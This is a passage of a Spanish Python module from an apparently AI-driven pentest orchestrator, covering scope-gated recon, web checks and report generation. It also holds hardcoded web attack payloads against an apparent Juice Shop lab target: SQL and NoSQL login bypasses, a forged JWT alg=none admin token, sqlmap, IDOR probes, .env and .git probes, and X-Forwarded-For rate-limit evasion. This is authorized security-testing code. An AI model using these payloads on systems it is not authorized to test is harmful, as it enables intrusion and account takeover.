"""Especialistas por fase (Fase 2): recon, web y reporte.

Cada especialista trabaja con contexto acotado y pasa por la puerta del
orquestador antes de registrar cualquier acción contra un objetivo.
Las herramientas reales se invocan con ejecutores inyectables (como en
``sesiones.py``): en producción, comandos dentro del sandbox Kali; en
pruebas, salidas fijas. Ningún especialista toca la red por su cuenta.
"""

from __future__ import annotations

import re
import xml.etree.ElementTree as ET
from collections.abc import Callable
from pathlib import Path

from .estado import ORDEN_SEVERIDAD, Estado, Hallazgo
from .evidencia import verificar as verificar_evidencia
from .orquestador import Orquestador
from .puerta import Decision

EjecutorComando = Callable[[list[str]], str]

_RE_CWE = re.compile(r"^(?:CWE-)?(\d{1,6})$", re.IGNORECASE)


def normalizar_cwe(cwe: str | None) -> str | None:
    """Normaliza ``79`` o ``cwe-79`` a ``CWE-79``; None si no es válido."""
    if not cwe:
        return None
    coincidencia = _RE_CWE.match(cwe.strip())
    if not coincidencia:
        raise ValueError(f"CWE no válido: {cwe!r} (formato: CWE-79)")
    return f"CWE-{int(coincidencia.group(1))}"


# -- recon -----------------------------------------------------------------


def parsear_nmap_xml(texto: str) -> list[dict]:
    """Parsea la salida XML de nmap (``-oX``) a inventario de activos.

    Devuelve una lista de dicts: host, estado y puertos abiertos con
    servicio y versión cuando nmap los detectó.
    """
    try:
        raiz = ET.fromstring(texto)
    except ET.ParseError as exc:
        raise ValueError(f"XML de nmap no válido: {exc}") from exc
    activos: list[dict] = []
    for host in raiz.iter("host"):
        estado = host.find("status")
        direccion = None
        for addr in host.findall("address"):
            if addr.get("addrtype") in ("ipv4", "ipv6"):
                direccion = addr.get("addr")
                break
            if direccion is None:
                direccion = addr.get("addr")
        if not direccion:
            continue
        puertos: list[dict] = []
        for puerto in host.iter("port"):
            estado_puerto = puerto.find("state")
            if estado_puerto is None or estado_puerto.get("state") != "open":
                continue
            servicio = puerto.find("service")
            nombre = servicio.get("name", "") if servicio is not None else ""
            version = ""
            if servicio is not None:
                version = " ".join(
                    parte for parte in (
                        servicio.get("product", ""), servicio.get("version", "")
                    ) if parte
                ).strip()
            puertos.append({
                "puerto": int(puerto.get("portid", "0")),
                "protocolo": puerto.get("protocol", "tcp"),
                "servicio": nombre,
                "version": version,
            })
        activos.append({
            "host": direccion,
            "estado": estado.get("state", "") if estado is not None else "",
            "puertos": sorted(puertos, key=lambda p: p["puerto"]),
        })
    return activos


class Recon:
    """Especialista de reconocimiento: inventario de activos y puertos."""

    def __init__(self, orquestador: Orquestador) -> None:
        self.orquestador = orquestador
        self.estado: Estado = orquestador.estado

    def importar_nmap(self, encargo_id: int, texto_xml: str) -> dict:
        """Registra el inventario de una salida nmap, solo en alcance.

        Cada host descubierto pasa por la puerta con la acción
        ``reconocimiento``: el que esté fuera del contrato no se
        registra como objetivo y la denegación queda en la evidencia.
        """
        registrados: list[str] = []
        denegados: list[str] = []
        for activo in parsear_nmap_xml(texto_xml):
            host = activo["host"]
            decision = self.orquestador.proponer_accion(
                encargo_id, host, "reconocimiento"
            )
            if not decision.permitido:
                denegados.append(host)
                continue
            servicios = {
                str(p["puerto"]): {
                    "protocolo": p["protocolo"], "servicio": p["servicio"],
                    "version": p["version"],
                }
                for p in activo["puertos"]
            }
            self.estado.registrar_objetivo(
                encargo_id, "ip", host,
                puertos=[p["puerto"] for p in activo["puertos"]],
                servicios=servicios, origen="recon",
                estado="descubierto" if activo["estado"] == "up"
                       else "en_alcance",
            )
            registrados.append(host)
        self.orquestador.registrar_evento(
            encargo_id, "recon_importado",
            f"Inventario recon: {len(registrados)} activos en alcance, "
            f"{len(denegados)} fuera de alcance denegados",
            {"registrados": registrados, "denegados": denegados},
        )
        return {"registrados": registrados, "denegados": denegados}

    def ejecutar(self, contexto: dict,
                 ejecutor: EjecutorComando) -> dict:
        """Corre nmap contra el objetivo de la tarea vía el ejecutor.

        El comando se construye aquí; quién lo ejecuta (sandbox real o
        salida fija en pruebas) lo decide el ejecutor inyectado. La
        puerta ya autorizó la tarea antes de llegar a este punto.
        """
        host = contexto["tarea"]["host"]
        comando = ["nmap", "-sV", "-oX", "-", host]
        salida = ejecutor(comando)
        resultado = self.importar_nmap(contexto["encargo_id"], salida)
        return {"comando": comando, **resultado}


# -- web -------------------------------------------------------------------


class Web:
    """Especialista web: comprobaciones autorizadas y hallazgos."""

    def __init__(self, orquestador: Orquestador) -> None:
        self.orquestador = orquestador
        self.estado: Estado = orquestador.estado

    def registrar_comprobacion(self, encargo_id: int, host: str,
                               nombre: str, resultado: str,
                               puerto: int | None = None,
                               detalle: str = "") -> Decision:
        """Registra una comprobación web si la puerta la permite."""
        decision = self.orquestador.proponer_accion(
            encargo_id, host, "explotacion", puerto=puerto
        )
        if decision.permitido:
            destino = host if puerto is None else f"{host}:{puerto}"
            self.orquestador.registrar_evento(
                encargo_id, "comprobacion_web",
                f"Comprobación web «{nombre}» en {destino}: {resultado}"
                + (f" — {detalle}" if detalle else ""),
                {"host": host, "puerto": puerto, "comprobacion": nombre,
                 "resultado": resultado},
            )
        return decision

    def registrar_hallazgo(self, encargo_id: int, titulo: str,
                           severidad: str, host: str,
                           puerto: int | None = None,
                           descripcion: str = "", evidencia: str = "",
                           cwe: str | None = None,
                           tarea_id: int | None = None,
                           estado: str = "confirmado") -> Hallazgo | None:
        """Registra un hallazgo con severidad/CWE si está en alcance.

        Fuera de alcance devuelve None y la denegación queda registrada;
        nunca se guarda un hallazgo contra un objetivo no autorizado.
        """
        decision = self.orquestador.proponer_accion(
            encargo_id, host, "explotacion", puerto=puerto
        )
        if not decision.permitido:
            return None
        hallazgo = self.estado.registrar_hallazgo(
            encargo_id, titulo, severidad, descripcion=descripcion,
            evidencia=evidencia, cwe=normalizar_cwe(cwe), host=host,
            puerto=puerto, tarea_id=tarea_id, estado=estado,
        )
        self.orquestador.registrar_evento(
            encargo_id, "hallazgo",
            f"Hallazgo {hallazgo.severidad}: {titulo} en {host}"
            + (f":{puerto}" if puerto else "")
            + (f" ({hallazgo.cwe})" if hallazgo.cwe else ""),
            {"hallazgo": hallazgo.id, "severidad": hallazgo.severidad,
             "cwe": hallazgo.cwe, "host": host, "puerto": puerto},
        )
        return hallazgo

    def ejecutar(self, contexto: dict,
                 comprobaciones: list[dict]) -> dict:
        """Aplica una lista de comprobaciones/hallazgos ya obtenidos.

        Cada elemento: ``nombre``, ``resultado`` y opcionalmente
        ``hallazgo`` con titulo/severidad/cwe/descripcion/evidencia.
        La obtención real (herramienta en el sandbox) ocurre fuera; aquí
        se impone la puerta y se registra con disciplina.
        """
        tarea = contexto["tarea"]
        hechas = 0
        hallazgos = 0
        for comprobacion in comprobaciones:
            decision = self.registrar_comprobacion(
                contexto["encargo_id"], tarea["host"],
                comprobacion["nombre"], comprobacion.get("resultado", ""),
                puerto=tarea["puerto"],
                detalle=comprobacion.get("detalle", ""),
            )
            if not decision.permitido:
                continue
            hechas += 1
            datos = comprobacion.get("hallazgo")
            if datos:
                hallazgo = self.registrar_hallazgo(
                    contexto["encargo_id"], datos["titulo"],
                    datos["severidad"], tarea["host"],
                    puerto=tarea["puerto"],
                    descripcion=datos.get("descripcion", ""),
                    evidencia=datos.get("evidencia", ""),
                    cwe=datos.get("cwe"), tarea_id=tarea["id"],
                )
                if hallazgo is not None:
                    hallazgos += 1
        return {"comprobaciones": hechas, "hallazgos": hallazgos}



def _agrupar_hallazgos(hallazgos):
    """Agrupa hallazgos equivalentes (misma clave canónica).

    Conserva el de mayor severidad (y descripción más larga) y
    anexa las evidencias/títulos de los duplicados, para que el
    informe no cuente dos veces el mismo problema (HTTP en claro
    del modelo + detector, CSP débil + ausente en un CSS).
    """
    from dataclasses import replace

    from .ataque import clave_canonica_hallazgo

    grupos: dict = {}
    orden: list = []
    for h in hallazgos:
        clave = clave_canonica_hallazgo(h.titulo, h.host, h.puerto)
        if clave not in grupos:
            grupos[clave] = h
            orden.append(clave)
            continue
        previo = grupos[clave]
        mejor, otro = (h, previo) if (
            ORDEN_SEVERIDAD[h.severidad]
            < ORDEN_SEVERIDAD[previo.severidad]) else (previo, h)
        evidencias = [e for e in (mejor.evidencia, otro.evidencia)
                      if e and e not in mejor.evidencia]
        descripcion = mejor.descripcion
        nota = (f"Hallazgo equivalente agrupado: «{otro.titulo}» "
                f"({otro.severidad}).")
        if nota not in descripcion:
            descripcion = (descripcion + "\n\n" + nota).strip()
        grupos[clave] = replace(
            mejor, descripcion=descripcion,
            evidencia=" | ".join(evidencias) or mejor.evidencia)
    return [grupos[c] for c in orden]


def _conteo_severidades(hallazgos) -> dict:
    conteo: dict = {}
    for h in hallazgos:
        conteo[h.severidad] = conteo.get(h.severidad, 0) + 1
    return dict(sorted(conteo.items(),
                       key=lambda kv: ORDEN_SEVERIDAD[kv[0]]))


# -- reporte ---------------------------------------------------------------


class Reporte:
    """Especialista de reporte: informe en español desde estado+evidencia."""

    def __init__(self, orquestador: Orquestador) -> None:
        self.orquestador = orquestador
        self.estado: Estado = orquestador.estado

    def generar_informe(self, encargo_id: int) -> str:
        encargo = self.estado.obtener_encargo(encargo_id)
        contrato = self.orquestador.contrato_de(encargo_id)
        resumen = self.estado.resumen(encargo_id)
        objetivos = self.estado.listar_objetivos(encargo_id)
        tareas = self.estado.listar_tareas(encargo_id)
        hallazgos = _agrupar_hallazgos(
            self.estado.listar_hallazgos(encargo_id))
        denegaciones = self.estado.listar_eventos(encargo_id, "denegacion")

        lineas: list[str] = [
            f"# Informe de encargo — {encargo.nombre}",
            "",
            "> Informe generado por Optimus Prime a partir del estado del "
            "encargo y su evidencia encadenada SHA-256. Solo uso "
            "autorizado: todo lo aquí descrito ocurrió dentro del "
            "contrato de alcance firmado.",
            "",
            "## Autorización y alcance",
            "",
            f"- **Autorización:** {contrato.autorizacion_referencia} "
            f"(otorgada por {contrato.autorizacion_otorgada_por}, "
            f"{contrato.autorizacion_fecha})",
            f"- **Ventana:** {contrato.ventana_inicio.isoformat()} → "
            f"{contrato.ventana_fin.isoformat()}",
            f"- **Acciones permitidas:** "
            f"{', '.join(sorted(contrato.acciones_permitidas))}",
            f"- **Acciones prohibidas:** "
            f"{', '.join(sorted(contrato.acciones_prohibidas)) or '(ninguna)'}",
            f"- **Límite de ritmo:** "
            f"{contrato.max_peticiones_por_segundo} peticiones/segundo",
            f"- **Estado del encargo:** {encargo.estado}"
            + (" (parada global activa)" if encargo.detenido else ""),
            "",
            "## Resumen",
            "",
            f"- Objetivos registrados: {resumen['objetivos']}",
            "- Tareas: " + ", ".join(
                f"{estado} {cantidad}"
                for estado, cantidad in resumen["tareas"].items() if cantidad
            ) or "- Tareas: ninguna",
            "- Hallazgos por severidad: " + ", ".join(
                f"{severidad} {cantidad}"
                for severidad, cantidad in
                _conteo_severidades(hallazgos).items() if cantidad
            ) + " (equivalentes agrupados)"
            if hallazgos
            else "- Hallazgos: ninguno registrado",
            f"- Denegaciones de la puerta: {resumen['denegaciones']}",
            "",
            "## Objetivos e inventario",
            "",
        ]
        if objetivos:
            lineas += ["| Objetivo | Tipo | Origen | Puertos abiertos |",
                       "|---|---|---|---|"]
            for objetivo in objetivos:
                puertos = ", ".join(
                    f"{p} ({objetivo.servicios.get(str(p), {}).get('servicio', '?')})"
                    if objetivo.servicios.get(str(p), {}).get("servicio")
                    else str(p)
                    for p in objetivo.puertos
                ) or "—"
                lineas.append(
                    f"| {objetivo.valor} | {objetivo.tipo} | "
                    f"{objetivo.origen} | {puertos} |"
                )
        else:
            lineas.append("Sin objetivos registrados.")
        lineas += ["", "## Tareas por fase", ""]
        if tareas:
            lineas += ["| # | Fase | Especialista | Tarea | Estado |",
                       "|---|---|---|---|---|"]
            for tarea in tareas:
                lineas.append(
                    f"| {tarea.id} | {tarea.fase} | {tarea.especialista} | "
                    f"{tarea.titulo} | {tarea.estado} |"
                )
        else:
            lineas.append("Sin tareas en el plan.")
        lineas += ["", "## Hallazgos", ""]
        if hallazgos:
            for hallazgo in sorted(
                hallazgos,
                key=lambda h: (ORDEN_SEVERIDAD[h.severidad], h.id),
            ):
                destino = hallazgo.host or "—"
                if hallazgo.puerto:
                    destino += f":{hallazgo.puerto}"
                lineas += [
                    f"### [{hallazgo.severidad}] {hallazgo.titulo}",
                    "",
                    f"- **Objetivo:** {destino}",
                    f"- **CWE:** {hallazgo.cwe or 'sin clasificar'}",
                ]
                if hallazgo.cvss_base is not None:
                    lineas.append(
                        f"- **CVSS v3.1:** {hallazgo.cvss_base:.1f} "
                        f"(`{hallazgo.cvss_vector}`)")
                if hallazgo.verificado:
                    lineas.append(
                        f"- **Verificado:** sí ({hallazgo.metodo_verificacion}"
                        + (f" — {hallazgo.detalle_verificacion}"
                           if hallazgo.detalle_verificacion else "") + ")")
                lineas.append(f"- **Estado:** {hallazgo.estado}")
                from .cumplimiento import MARCOS as _MARCOS, controles_de
                _mapa = controles_de(hallazgo.cwe)
                _ctrl = "; ".join(
                    f"{nombre}: " + ", ".join(cid for cid, _ in _mapa[clave])
                    for clave, nombre in _MARCOS if _mapa[clave])
                if _ctrl:
                    lineas.append(f"- **Cumplimiento:** {_ctrl}")
                if hallazgo.descripcion:
                    lineas += ["", hallazgo.descripcion]
                if hallazgo.evidencia:
                    lineas += ["", f"**Evidencia:** {hallazgo.evidencia}"]
                lineas += _cita_intercambio(self.estado, hallazgo.id)
                from .ataque import forma_de_ataque
                forma = forma_de_ataque({
                    "titulo": hallazgo.titulo, "cwe": hallazgo.cwe,
                    "host": hallazgo.host, "puerto": hallazgo.puerto,
                    "evidencia": hallazgo.evidencia})
                lineas += ["", "**Cómo se ataca** (reproducible en el "
                           "laboratorio autorizado):", ""]
                lineas += [f"{i}. {paso}" for i, paso in
                           enumerate(forma["como_se_ataca"], 1)]
                lineas += ["", f"Comando/petición: `{forma['comando']}`",
                           "",
                           f"Confirma el hallazgo: {forma['confirmacion']}",
                           "", "**Cómo se corrige:**", ""]
                lineas += [f"- {paso}" for paso in forma["como_se_corrige"]]
                # Fase 8: paquete de defensa por hallazgo.
                from .defensa import paquete_defensa
                defensa = paquete_defensa({
                    "titulo": hallazgo.titulo,
                    "severidad": hallazgo.severidad,
                    "cwe": hallazgo.cwe})
                prioridad = defensa["prioridad"]
                lineas += [
                    "",
                    f"**Prioridad de corrección:** "
                    f"{prioridad['nivel']} — "
                    f"{prioridad['plazo_sugerido']}",
                    "",
                    "**Regla de detección sugerida** (borrador propio "
                    "estilo Sigma/WAF; adaptar y probar con tráfico "
                    "legítimo antes de bloquear):",
                    "",
                    "```yaml",
                    defensa["regla_deteccion"].rstrip(),
                    "```",
                    "",
                    f"**Verificación:** {defensa['verificacion']}",
                    "",
                ]
        else:
            lineas.append(
                "Sin hallazgos registrados. Esto no prueba ausencia de "
                "vulnerabilidades: prueba lo que se comprobó en el alcance."
            )
        coberturas = self.estado.listar_eventos(encargo_id, "cobertura_web")
        if coberturas:
            c = coberturas[-1].datos or {}
            lineas += ["", "## Cobertura web real", "",
                f"- **Modo:** {c.get('modo')} (simulación no toca el objetivo; real ejecuta en sandbox)",
                f"- **Intensidad:** {c.get('intensidad')} · ritmo del contrato {c.get('ritmo_contrato')}/s · DoS prohibido",
                f"- **URLs:** {c.get('urls_visitadas')} visitadas / {c.get('urls_descubiertas')} descubiertas",
                f"- **Formularios:** {c.get('formularios')} · parámetros {c.get('parametros')} · sondas de superficie {c.get('sondas_superficie')}",
                f"- **Acciones:** {c.get('acciones_ejecutadas')} ejecutadas, {c.get('acciones_simuladas')} simuladas",
                f"- **Juice Shop detectado:** {c.get('juice_shop_detectado')} (sin huella no se lanzan sus rutas)",
                f"- **Post-explotación permitida por contrato:** {c.get('post_explotacion_permitida')}"]
            nav = c.get("navegador") or {}
            if nav:
                if nav.get("disponible"):
                    lineas.append(
                        "- **Navegador headless:** "
                        f"{nav.get('paginas')} páginas renderizadas, "
                        f"{nav.get('enlaces_renderizados')} enlaces JS, "
                        f"{nav.get('sondas')} sondas DOM XSS, "
                        f"{nav.get('confirmadas')} confirmadas")
                else:
                    lineas.append(
                        "- **Navegador headless:** no disponible "
                        f"({nav.get('estado')})"
                        + (f" — {nav['motivo']}"
                           if nav.get("motivo") else "")
                        + "; la corrida siguió con sondas curl")
            if c.get("aviso_intensidad"):
                lineas.append(
                    f"- **Aviso:** {c['aviso_intensidad']}")
        # Fase 10.2: diagnóstico de sondas NoSQL/SSRF.
        diagnosticos = self.estado.listar_eventos(
            encargo_id, "diagnostico_sondas")
        cobertura = (coberturas[-1].datos or {}) if coberturas else {}
        aplica_juice = (cobertura.get("juice_shop_detectado")
                        or cobertura.get("modo") == "simulacion"
                        or not coberturas)
        if diagnosticos and aplica_juice:
            datos = diagnosticos[-1].datos or {}
            cadena = datos.get("cadena") or {}
            lineas += ["", "## Diagnóstico de sondas NoSQL/SSRF", "",
                       f"- Cadena: token presente "
                       f"{cadena.get('token_presente')}, id de usuario "
                       f"presente {cadena.get('usuario_id_presente')}, "
                       f"captcha presente "
                       f"{cadena.get('captcha_presente')}", ""]
            for sonda in datos.get("sondas", []):
                detalle = ", ".join(
                    f"{k}={v}" for k, v in sonda.items()
                    if v is not None)
                lineas.append(f"- {detalle}")
        # Fase 8: grafo de activos sincronizado desde el estado.
        try:
            from .grafo import sincronizar_grafo, vista_grafo
            grafo = sincronizar_grafo(self.estado, encargo_id)
            lineas += ["", "## Grafo de activos", "",
                       "```", vista_grafo(grafo), "```"]
        except Exception as exc:  # el informe no se cae por el grafo
            lineas += ["", "## Grafo de activos", "",
                       f"Sin grafo disponible: {exc}"]
        lineas += ["", "## Denegaciones de la puerta de seguridad", ""]
        if denegaciones:
            lineas += [f"- {d.creado} — {d.detalle}" for d in denegaciones]
        else:
            lineas.append("Ninguna acción fue denegada durante el encargo.")
        lineas += ["", "## Evidencia", ""]
        ruta = self.orquestador.ruta_evidencia
        if ruta is not None and Path(ruta).exists():
            ok, errores = verificar_evidencia(ruta)
            eventos = self.estado.listar_eventos(encargo_id)
            hashes = [e.hash_evidencia for e in eventos if e.hash_evidencia]
            lineas.append(
                f"- Registro `{ruta}`: cadena SHA-256 "
                + ("íntegra, verificada sin errores." if ok
                   else f"NO íntegra: {'; '.join(errores)}")
            )
            if hashes:
                lineas.append(f"- Último hash del encargo: `{hashes[-1]}`")
        else:
            lineas.append(
                "- Sin archivo de evidencia asociado a este encargo."
            )
        # W26: resumen de cumplimiento (orientativo) por marco.
        from .cumplimiento import resumen_cumplimiento
        resumen_cum = resumen_cumplimiento(self.estado, encargo_id)
        lineas += ["", "## Cumplimiento (orientativo)", "",
                   "Correspondencia orientativa de las brechas abiertas con "
                   "controles de marcos de uso común. No sustituye el "
                   "criterio de un auditor.", ""]
        if resumen_cum["total_hallazgos"]:
            for _clave, marco in resumen_cum["marcos"].items():
                lineas += ["", f"### {marco['nombre']}", ""]
                if marco["controles"]:
                    lineas += ["| Control | Severidad | Hallazgos |",
                               "| --- | --- | --- |"]
                    for c in marco["controles"]:
                        lineas.append(
                            f"| {c['id']} — {c['etiqueta']} "
                            f"| {c['severidad_max']} "
                            f"| {len(c['hallazgos'])} |")
                else:
                    lineas.append("Sin controles implicados.")
        else:
            lineas.append(
                "Sin brechas abiertas que mapear a controles.")
        # W27: inteligencia CVE/KEV por banner de servicio.
        from .cve_kev import correlacionar_encargo as _corr_cve
        intel = _corr_cve(self.estado, encargo_id)
        lineas += ["", "## Inteligencia CVE/KEV", "",
                   "Coincidencias por banner (servicio y versión) con un "
                   "catálogo local de CVEs públicas y del catálogo KEV de "
                   "CISA. Señal para confirmar la versión exacta, no un "
                   "hallazgo probado.", ""]
        if intel["total"]:
            lineas += [f"Coincidencias: {intel['total']} "
                       f"(en KEV: {intel['kev']}). "
                       f"Catálogo al corte {intel['fecha_corte']}.", "",
                       "| CVE | KEV | Severidad | Servicio | "
                       "Destino | Detalle |",
                       "| --- | --- | --- | --- | --- | --- |"]
            for c in intel["coincidencias"]:
                destino = c["host"] + (f":{c['puerto']}"
                                       if c["puerto"] else "")
                banner = (c["version"] or c["servicio"] or "—")
                lineas.append(
                    f"| {c['id']} | {'sí' if c['kev'] else 'no'} "
                    f"| {c['severidad']} | {banner} | {destino} "
                    f"| {c['desc']} |")
        else:
            lineas.append(
                "Sin coincidencias de CVE/KEV en los servicios detectados.")
        lineas.append("")
        return "\n".join(lineas)

    def generar_informe_html(self, encargo_id: int,
                             lang: str = "es") -> str:
        """Informe como documento HTML autónomo e imprimible (W21)."""

        from datetime import datetime, timezone
        from .informe_html import informe_html

        markdown = self.generar_informe(encargo_id)
        encargo = self.estado.obtener_encargo(encargo_id)
        fecha = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        titulo = f"Optimus Prime — {encargo.nombre}"
        return informe_html(markdown, titulo, fecha, lang)

    def guardar_informe(self, encargo_id: int,
                        ruta: str | Path = "informe.md",
                        formato: str = "md",
                        lang: str = "es") -> Path:
        destino = Path(ruta)
        destino.parent.mkdir(parents=True, exist_ok=True)
        if formato == "html":
            contenido = self.generar_informe_html(encargo_id, lang)
        else:
            contenido = self.generar_informe(encargo_id)
        destino.write_text(contenido, encoding="utf-8")
        self.orquestador.registrar_evento(
            encargo_id, "informe_generado",
            f"Informe generado en {destino}",
            {"ruta": str(destino), "formato": formato},
        )
        return destino

    def ejecutar(self, contexto: dict,
                 ruta: str | Path = "informe.md") -> dict:
        destino = self.guardar_informe(contexto["encargo_id"], ruta)
        return {"informe": str(destino)}


# -- especialistas por clase OWASP (Fase 6) --------------------------------
#
# Cada clase tiene prompt propio y acciones base deterministas contra el
# objetivo del contrato. Las acciones base usan solo argv de la lista
# blanca del ejecutor sandbox; la puerta decide antes de ejecutar. Los
# payloads van codificados en URL para no usar metacaracteres de shell.

def _cita_intercambio(estado, hallazgo_id: int) -> list[str]:
    """Cita el intercambio HTTP probatorio y su curl de reproducción (W11).

    Secretos ya redactados en la base; el curl se reproduce volviendo a
    poner el token real."""
    try:
        filas = estado.listar_intercambios(limite=1,
                                            hallazgo_id=hallazgo_id)
    except Exception:
        return []
    if not filas:
        return []
    x = filas[0]
    codigo = f" → HTTP {x.estado_codigo}" if x.estado_codigo else ""
    partes = ["curl", "-i", "-X", x.metodo]
    for cab in (x.req_cabeceras or "").splitlines():
        if cab.strip():
            partes += ["-H", f"'{cab.strip()}'"]
    if x.req_cuerpo:
        partes += ["--data", f"'{x.req_cuerpo.splitlines()[0][:200]}'"]
    partes.append(f"'{x.url}'")
    return ["", f"**Intercambio probatorio:** `{x.metodo} {x.url}{codigo}` "
            f"(vía {x.herramienta})",
            "", "Reproducción (vuelve a poner tu token; secretos "
            "redactados):", "", f"```\n{' '.join(partes)}\n```"]


def _base_url(host: str, puerto: int | None) -> str:
    puerto = puerto or 80
    esquema = "https" if puerto == 443 else "http"
    return f"{esquema}://{host}:{puerto}"


def _curl(url: str, *extra: str) -> list[str]:
    return ["curl", "-s", "-i", "--max-time", "10", *extra, url]


# JWT alg=none de prueba (cabecera/payload/sin firma), solo para
# comprobar si el blanco lo acepta; no es una credencial real.
_JWT_ALG_NONE = (
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0."
    "eyJkYXRhIjp7ImlkIjoxLCJyb2xlIjoiYWRtaW4ifX0.")


class EspecialistaOWASP:
    """Especialista de una clase OWASP con prompt y acciones base."""

    clave = "generico"
    nombre = "Genérico"
    cwe = None
    prompt = ""

    def acciones_base(self, host: str,
                      puerto: int | None) -> list[list[str]]:
        raise NotImplementedError


class Inyeccion(EspecialistaOWASP):
    clave = "inyeccion"
    nombre = "Inyección (SQL/NoSQL)"
    cwe = "CWE-89"
    prompt = (
        "Especialista en inyección: prueba parámetros de búsqueda y "
        "login con comillas, booleanos y UNION acotados, y sqlmap con "
        "nivel/riesgo bajos. Sin volcado de datos: confirma la "
        "inyección con banner/usuario actual como máximo.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
        return [
            _curl(f"{base}/rest/products/search?q=%27"),
            _curl(f"{base}/search?q=%27"),
            ["sqlmap", "-u",
             f"{base}/rest/products/search?q=test",
             "--batch", "--level", "2", "--risk", "1",
             "--technique", "BEU", "--threads", "2",
             "--timeout", "15", "--retries", "1", "--banner",
             "--disable-coloring"],
            _curl(f"{base}/rest/user/login", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"email":"\' OR 1=1--","password":"x"}'),
            # Fase 10: NoSQL de lectura en track-order con control
            # inexistente (diferencial de conteos, sin volcado).
            # q[$ne] en búsqueda es SQL y el operador en reseñas
            # modificaría todas: ninguna de las dos se usa.
            _curl(f"{base}/rest/track-order/"
                  "optimus-inexistente-7f3a"),
            _curl(f"{base}/rest/track-order/"
                  "%27%20%7C%7C%20true%20%7C%7C%20%27"),
            _curl(f"{base}/rest/track-order/%27%7C%7Ctrue%7C%7C%27"),
            # Fase 10.3: lectura diferencial de reseñas.
            _curl(f"{base}/rest/products/999999/reviews"),
            _curl(f"{base}/rest/products/999999%7C%7Ctrue/reviews"),
        ]


class XSS(EspecialistaOWASP):
    clave = "xss"
    nombre = "XSS"
    cwe = "CWE-79"
    prompt = (
        "Especialista en XSS: refleja marcadores únicos codificados en "
        "búsqueda y parámetros, revisa si vuelven sin codificar y si "
        "faltan cabeceras CSP/X-Content-Type-Options. Sin robar "
        "sesiones: marcador inocuo y evidencia de reflexión.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
        marcador = "%3Coptimus-xss-7f3a%3E"
        # Fase 10: el POST de feedback sin captcha se rechaza y la
        # SPA no refleja en HTML servidor; la cadena autenticada
        # (cadena.py) guarda el marcador en reseña/feedback con
        # captcha. Aquí: reflexión, captcha, listados y JS.
        return [
            _curl(f"{base}/search?q={marcador}"),
            _curl(f"{base}/rest/products/search?q={marcador}"),
            _curl(f"{base}/rest/captcha"),
            _curl(f"{base}/rest/products/1/reviews"),
            _curl(f"{base}/api/Feedbacks"),
            # Fase 10: JS del blanco para DOM XSS (sumideros HTML).
            _curl(f"{base}/main.js"),
            _curl(f"{base}/", "-I"),
        ]


class AutenticacionJWT(EspecialistaOWASP):
    clave = "autenticacion-jwt"
    nombre = "Autenticación y JWT"
    cwe = "CWE-287"
    prompt = (
        "Especialista en autenticación/JWT: credenciales por defecto "
        "conocidas de laboratorio, JWT alg=none, tokens sin expiración "
        "y endpoints de identidad sin sesión. Máximo unas pocas "
        "credenciales documentadas, sin fuerza bruta.")

    def acciones_base(self, host, puerto, ritmo: int = 5):
        base = _base_url(host, puerto)
        acciones = [
            _curl(f"{base}/rest/user/login", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"email":"admin@juice-sh.op",'
                        '"password":"admin123"}'),
            _curl(f"{base}/rest/user/whoami",
                  "-H", f"Authorization: Bearer {_JWT_ALG_NONE}"),
            _curl(f"{base}/api/Users",
                  "-H", f"Authorization: Bearer {_JWT_ALG_NONE}"),
            _curl(f"{base}/encryptionkeys/jwt.pub"),
            _curl(f"{base}/rest/user/login", "-X", "POST",
                  "-H", "Content-Type: application/json",
                  "-d", '{"email":{"$ne":null},'
                        '"password":{"$ne":null}}'),
        ]
        # Fase 8: ráfaga acotada al ritmo del contrato (máx. 5) de
        # login fallido de laboratorio variando X-Forwarded-For, para
        # detectar ausencia de límite/bloqueo. No es fuerza bruta.
        for i in range(max(1, min(ritmo, 5))):
            acciones.append(_curl(
                f"{base}/rest/user/login", "-X", "POST",
                "-H", "Content-Type: application/json",
                "-H", f"X-Forwarded-For: 10.77.0.{10 + i}",
                "-d", '{"email":"optimus-lab@example.invalid",'
                      f'"password":"incorrecta-{i + 1}"}}'))
        return acciones


class ControlAccesoIDOR(EspecialistaOWASP):
    clave = "control-acceso-idor"
    nombre = "Control de acceso e IDOR"
    cwe = "CWE-862"
    prompt = (
        "Especialista en control de acceso: IDOR por id secuencial en "
        "usuarios, cestas y direcciones, listados sin autenticación y "
        "mass assignment en registro. Solo lectura salvo el registro "
        "de prueba en laboratorio.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
        return [
            _curl(f"{base}/api/Users/1"),
            _curl(f"{base}/api/Users/2"),
            _curl(f"{base}/rest/basket/1"),
            _curl(f"{base}/api/Addresss/1"),
            _curl(f"{base}/rest/user/authentication-details"),
            _curl(f"{base}/api/Users"),
            _curl(f"{base}/api/Users", "-H",
                  "Origin: https://optimus.invalid"),
            _curl(f"{base}/api/Users", "-X", "OPTIONS"),
        ]


class ExposicionDatos(EspecialistaOWASP):
    clave = "exposicion-datos"
    nombre = "Exposición de datos y configuración"
    cwe = "CWE-200"
    prompt = (
        "Especialista en exposición: robots, .git, .env, /ftp, "
        "métricas, documentación de API y descubrimiento de rutas con "
        "gobuster y la wordlist pequeña. Registra qué responde sin "
        "autenticación, sin descargar bases completas.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
        return [
            _curl(f"{base}/robots.txt"),
            _curl(f"{base}/.git/HEAD"),
            _curl(f"{base}/ftp"),
            _curl(f"{base}/metrics"),
            _curl(f"{base}/api-docs"),
            _curl(f"{base}/.env"),
            _curl(f"{base}/backup.zip"),
            ["gobuster", "dir", "-u", f"{base}/",
             "-w", "/usr/share/optimus/wordlist.txt",
             "-t", "5", "--timeout", "10s", "-q", "--no-error"],
            ["whatweb", "-a", "3", "--no-errors", f"{base}/"],
        ]


class SSRFSubida(EspecialistaOWASP):
    clave = "ssrf-subida"
    nombre = "SSRF y subida de archivos"
    cwe = "CWE-918"
    prompt = (
        "Especialista en SSRF/subida: importación de URL solo hacia "
        "el loopback/propio objetivo del contrato con sesión de "
        "laboratorio (nunca a terceros ni a la nube), open redirect "
        "con destino marcador .invalid y bypass de lista blanca, y "
        "superficie de subida. Sin subir código ejecutable.")

    def acciones_base(self, host, puerto):
        base = _base_url(host, puerto)
